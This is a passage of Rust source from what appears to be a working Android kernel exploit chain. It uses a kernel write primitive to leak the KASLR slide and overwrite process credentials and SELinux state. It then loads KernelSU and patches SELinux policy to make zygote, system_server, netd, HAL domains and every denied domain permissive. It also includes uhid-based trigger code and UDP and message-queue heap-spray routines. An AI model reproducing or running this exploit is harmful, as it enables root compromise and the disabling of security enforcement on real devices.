        pairs.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect()
    };
    let read_file = |p: &str| -> Option<String> {
        std::fs::read_to_string(p).ok().map(|v| v.trim().to_string())
    };

    let chain_t0 = std::time::Instant::now();
    sl!("chain S1: slide + selinux + funcs + cap_prm + gate leak");
    // bytes0..8 = cap_prm window; bytes28..30 = selinux [00,01]; 30 bytes.
    let wdata_s1 = format!("ffffffffff010000{}{}", "00".repeat(20), "0001");
    let rc = run(
        "S1",
        deadline_fast,
        &ev(&[
            ("P3_WRSIZE", "16"),
            ("P3_WSPECS", "224:16:2,288:32:2,0:32:2"),
            ("P3_PHASE4_MS", "30"),
            ("P3_WTARGETS", &format!("s{sel},s{vr},cred+0x38")),
            ("P3_WDATA", &wdata_s1),
            ("P3_WVERIFY", "9"),
            ("P3_CAPSET", "1"),
            ("P3_GATELEAK", "1"),
            ("P3_SLIDE_OUT", slide_f),
            ("P3_PHLE_OUT", phle_f),
            ("P3_PHLEORIG_OUT", phle_orig_f),
        ]),
    );
    sl!("chain S1 took {}ms (rc={rc:?})", chain_t0.elapsed().as_millis());
    let slide = match read_file(slide_f) {
        Some(v) => v,
        None => {
            sl!("chain: no slide file (S1 failed or parked)");
            return false;
        }
    };
    let phle = match read_file(phle_f) {
        Some(v) => v,
        None => {
            sl!("chain: no phle file (gate leak failed)");
            return false;
        }
    };
    sl!("chain slide={slide} phle={phle}");

    let t2 = std::time::Instant::now();
    sl!("chain S2: PHLE + NHLE zero");
    let rc = run(
        "S2",
        deadline_fast,
        &ev(&[
            ("P3_WRSIZE", "16"),
            ("P3_WSPECS", "288:32:2,352:32:2"),
            ("P3_PHASE4_MS", "30"),
            ("P3_NO_LAND_CHECK", "1"),
            ("P3_WTARGETS", &format!("{phle},s{nhle}")),
            ("P3_WVERIFY", "9"),
            ("P3_SLIDE_NUM", &slide),
            ("P3_ARMED", "1"),
        ]),
    );
    sl!("chain S2 took {}ms (rc={rc:?})", t2.elapsed().as_millis());
    if rc != Some(0) {
        sl!("chain S2 failed rc={rc:?}");
        return false;
    }

    let t3 = std::time::Instant::now();
    sl!("chain S3: cred(uid/prm) + bset -> kallsyms view -> ksud late-load");
    let mut s3 = ev(&[
        ("P3_WRSIZE", "16"),
        ("P3_WMIN", "-1"),
        ("P3_WSPECS", "0:16:16,160:32:2"),
        ("P3_PHASE4_MS", "30"),
        ("P3_WTARGETS", "cred+0x8,cred+0x48"),
        ("P3_WDATA", "0000000000000000000000000000000000000000ffffffffffffffff"),
        ("P3_CAPSET", "1"),
        ("P3_AUTO_MANAGER", "1"),
        ("P3_WVERIFY", "2"),
        ("P3_SLIDE_NUM", &slide),
        ("P3_ARMED", "1"),
    ]);
    if let Ok(m) = std::env::var("CHAIN_MANAGER") {
        sl!("chain manager override={m}");
        s3.push(("P3_MANAGER_PKG".into(), m));
    }
    let rc = run("S3", deadline_load, &s3);
    sl!("chain S3 took {}ms (rc={rc:?})", t3.elapsed().as_millis());

    // Restore the gate word we zeroed for the load: a zeroed PHLE breaks
    // vivo audio HAL checks on a zygote-only restart.
    if let Some(orig) = read_file(phle_orig_f) {
        let t4 = std::time::Instant::now();
        sl!("chain S4: restore PHLE={orig}");
        // The write primitive copies report bytes verbatim: send the
        // little-endian image of the saved value, zero-padded to 8 bytes.
        let ov = u64::from_str_radix(orig.trim_start_matches("0x"), 16).unwrap_or(0);
        let wdata: String = ov.to_le_bytes().iter().map(|b| format!("{b:02x}")).collect();
        let rc4 = run(
            "S4",
            deadline_fast,
            &ev(&[
                ("P3_WRSIZE", "16"),
                ("P3_WSPECS", "0:32:2"),
                ("P3_PHASE4_MS", "30"),
                ("P3_NO_LAND_CHECK", "1"),
                ("P3_WTARGETS", &phle.clone()),
                ("P3_WDATA", &wdata),
                ("P3_WVERIFY", "9"),
                ("P3_SLIDE_NUM", &slide),
                ("P3_ARMED", "1"),
            ]),
        );
        sl!("chain S4 took {}ms (rc={rc4:?})", t4.elapsed().as_millis());
    } else {
        sl!("chain: no phle_orig; gate word stays zeroed");
    }

    // 99491-style allow set, applied from the chain parent (shell identity,
    // normal mount namespace) exactly like the plant does: a script file is
    // piped into "<ksud> debug su".  The KSU late-load policy reload drops
    // vendor allows; hal_audio_default then crash-loops audio under Enforcing.
    if let Some(ksud) = read_file("/data/local/tmp/ksud_path") {
        let sep = "/data/local/tmp/chain_sep.txt";
        let mut sc = String::new();
        for l in [
            "allow domain unlabeled packet send",
            "allow domain unlabeled packet recv",
            "allow kernel unlabeled packet send",
            "allow kernel unlabeled packet recv",
        ] {
            sc.push_str(&format!("{ksud} sepolicy patch '{l}'\n"));
        }
        for d in [
            "hal_audio_default",
            "hal_camera_default",
            "vivocameraserver",
            "hal_sensorfactory_default",
            "vendor_hal_poweroptservice_qti",
            "vendor_shsusrd",
            "zygote",
            "system_server",
            "netd",
            "logd",
            "hal_health_default",
        ] {
            sc.push_str(&format!("{ksud} sepolicy patch 'permissive {d}'\n"));
        }
        sc.push_str(&format!(
            "for D in $(dmesg 2>/dev/null | sed -n 's/.*scontext=u:r:\\([a-z_0-9]*\\):s0.*permissive=0.*/\\1/p' | sort -u); do case \"$D\" in kernel|shell|init|ueventd) continue;; esac; {ksud} sepolicy patch \"permissive $D\"; done\ntrue\n"
        ));
        let _ = std::fs::write(sep, sc);
        let cmd = format!("'{ksud}' debug su < '{sep}'");
        let rc = std::process::Command::new("/system/bin/sh")
            .arg("-c")
            .arg(&cmd)
            .status()
            .ok()
            .and_then(|st| st.code());
        sl!("chain policy patch rc={rc:?}");
    } else {
        sl!("chain policy patch: no ksud path hint");
    }

    // The daemonized ksud child finishes the load a moment after rc=0.
    let mut live = false;
    for _ in 0..40 {
        live = std::fs::read_to_string("/proc/modules")
            .map(|m| m.contains("kernelsu"))
            .unwrap_or(false);
        if live {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    sl!(
        "chain done kernelsu_live={live} total={}ms",
        chain_t0.elapsed().as_millis()
    );
    live
}

pub fn stage_work() -> bool {
    let pid: u32 = std::env::var("P3_PID")
        .ok()
        .and_then(|v| u32::from_str_radix(v.trim_start_matches("0x"), 16).ok())
        .unwrap_or(0x2500);
    let mut pad = match make_dev("wk-pad", "wk/input0", pid, &crate::hid::bamboo_pad_descriptor()) {
        Ok(d) => d,
        Err(e) => {
            eprintln!("[-] pad: {e}");
            return false;
        }
    };
    let mut pen = match make_dev("wk-pen", "wk/input1", pid, &crate::hid::contactmax_pen_descriptor()) {
        Ok(d) => d,
        Err(e) => {
            eprintln!("[-] pen: {e}");
            return false;
        }
    };
    // settle: drain any pending events
    for _ in 0..100 {
        while let Ok(Some(_)) = pad.try_read() {}
        while let Ok(Some(_)) = pen.try_read() {}
        std::thread::sleep(Duration::from_millis(5));
    }
    // pad report id 16 with the mode-change bit set (wire byte 31 bit 2)
    let mut rep = [0u8; 32];
    rep[0] = 16;
    rep[31] = 0x00; // mode bit 0 != is_direct_mode(true) -> schedule work
    let _ = pad.send(&Event::input2(&rep));
    let mut pen_stop = false;
    let mut pen_evs = 0u32;
    let dl = Instant::now() + Duration::from_millis(2500);
    while Instant::now() < dl && !pen_stop {
        while let Ok(Some(ev)) = pen.try_read() {
            pen_evs += 1;
            match ev.kind() {
                uhid::UHID_STOP => {
                    pen_stop = true;
                    eprintln!("[wk] pen STOP");
                }
                uhid::UHID_START => eprintln!("[wk] pen START"),
                uhid::UHID_OPEN => eprintln!("[wk] pen OPEN"),
                uhid::UHID_CLOSE => eprintln!("[wk] pen CLOSE"),
                uhid::UHID_GET_REPORT => {
                    let _ = pen.send(&Event::get_report_reply(ev.id(), &[0x02, 0, 0]));
                }
                uhid::UHID_SET_REPORT => {
                    let _ = pen.send(&Event::set_report_reply(ev.id()));
                }
                other => eprintln!("[wk] pen event {other}"),
            }
        }
        while let Ok(Some(ev)) = pad.try_read() {
            match ev.kind() {
                uhid::UHID_STOP => eprintln!("[wk] pad STOP"),
                uhid::UHID_START => eprintln!("[wk] pad START"),
                uhid::UHID_OPEN => eprintln!("[wk] pad OPEN"),
                uhid::UHID_CLOSE => eprintln!("[wk] pad CLOSE"),
                uhid::UHID_GET_REPORT => {
                    let _ = pad.send(&Event::get_report_reply(ev.id(), &[0x02, 0, 0]));
                }
                other => eprintln!("[wk] pad event {other}"),
            }
        }
        std::thread::sleep(Duration::from_millis(5));
    }
    eprintln!("[wk] pen_events={pen_evs} pen_branch={pen_stop}");
    if pen_stop {
        eprintln!("[+] shared->pen pairing works; mode-change work reached the pen");
        true
    } else {
        eprintln!("[-] work did not touch the pen (pairing or trigger failed)");
        false
    }
}

pub fn stage_race_b() -> bool {
    eprintln!("[-] race B not implemented yet (fence + finit)");
    false
}

extern "C" {
    fn msgget(key: i32, flags: i32) -> i32;
    fn msgsnd(q: i32, msgp: *const u8, sz: usize, flags: i32) -> i32;
}

struct MsgBuf {
    mtype: i64,
    data: [u8; 1600],
}

/// Micro experiment: hold `n` 2K-class objects of one carrier.
pub fn stage_spray(mode: &str, n: usize) -> bool {
    match mode {
        "udp" => {
            let (rx, tx) = match (
                std::net::UdpSocket::bind(("127.0.0.1", 0)),
                std::net::UdpSocket::bind(("127.0.0.1", 0)),
            ) {
                (Ok(r), Ok(t)) => (r, t),
                _ => return false,
            };
            let _ = rx.set_nonblocking(true);
            let mut sent = 0;
            for _ in 0..n {
                if tx.send_to(&[0x5au8; 1500], rx.local_addr().unwrap()).is_ok() {
                    sent += 1;
                }
            }
            eprintln!("udpspray sent={sent}");
            std::thread::sleep(std::time::Duration::from_secs(8));
            true
        }
        "msg" => {
            let q = unsafe { msgget(0x22334455, 0o1000 | 0o666) };
            if q < 0 {
                eprintln!("msgget failed");
                return false;
            }
            let buf = MsgBuf { mtype: 1, data: [0x5au8; 1600] };
            let mut sent = 0;
            for _ in 0..n {
                let rc = unsafe {
                    msgsnd(q, &buf as *const MsgBuf as *const u8, 1600, 0o4000)
                };
                if rc == 0 {
                    sent += 1;
                } else {
                    break;
                }
            }
            eprintln!("msgspray sent={sent}");
            std::thread::sleep(std::time::Duration::from_secs(8));
            true
        }
        _ => false,
    }
}
